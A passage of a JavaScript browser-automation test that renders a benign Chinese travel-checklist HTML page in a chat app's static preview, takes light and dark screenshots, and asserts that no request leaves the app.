  .badge { display: inline-block; padding: 2px 8px; border-radius: 999px; background: #e8f2ec; color: #1d6b3a; font-size: 12px; }
  table { width: 100%; border-collapse: collapse; font-size: 13px; margin-top: 6px; }
  th, td { border: 1px solid #d9dce0; padding: 6px 10px; text-align: left; }
  th { background: #f2f3f5; font-weight: 600; }
  ul { margin: 6px 0 0; padding-left: 20px; font-size: 13px; }
  .muted { color: #6a7178; font-size: 12px; margin-bottom: 0; }
</style></head><body>
  <h1>周末出行清单</h1>
  <p>这是一个<strong>静态预览</strong>：页面按白名单渲染，脚本和远程图片都不会运行或加载。</p>
  <div class="card">
    <div class="row"><img src="${SVG_ICON}" width="24" height="24" alt="图标"><span class="badge">已整理</span><span>杭州 · 小雨转多云 · 18°C</span></div>
    <table><thead><tr><th>物品</th><th>数量</th><th>备注</th></tr></thead>
    <tbody><tr><td>折叠伞</td><td>1</td><td>放在背包侧袋</td></tr><tr><td>充电宝</td><td>1</td><td>提前充满，记得带线</td></tr><tr><td>身份证</td><td>1</td><td>入住和取票都要用</td></tr></tbody></table>
    <ul><li>出发前检查门窗和电源</li><li>地铁 2 号线到东站，预留 40 分钟</li></ul>
    <p class="muted">最后更新：周五 21:30</p>
  </div>
</body></html>`;
  await theme('light');
  await one(`HTML 静态预览：\n\n${fenced('html', NICE_HTML)}`);
  await frame();
  await previewButton().click();
  const niceFrame = await childFrame();
  await niceFrame.waitForSelector('h1', { timeout: 5000 });
  await page.evaluate(() => document.querySelector('.md-preview')?.scrollIntoView({ block: 'center' }));
  await page.waitForTimeout(200);
  await page.screenshot({ path: resolve(out, 'chat-preview-html-zh-light.png') });

  await theme('dark');
  await one(`HTML 静态预览（深色）：\n\n${fenced('html', NICE_HTML)}`);
  await frame();
  await previewButton().click();
  const darkFrame = await childFrame();
  await darkFrame.waitForSelector('h1', { timeout: 5000 });
  await page.evaluate(() => document.querySelector('.md-preview')?.scrollIntoView({ block: 'center' }));
  await page.waitForTimeout(200);
  await page.screenshot({ path: resolve(out, 'chat-preview-html-zh-dark.png') });

  assert.deepEqual(offsite(), [], 'no request left the app throughout the proof');
  u.done();
  console.log(`ok: ${browser.version()}, screenshots in ${out}`);
} finally { await browser.close(); }
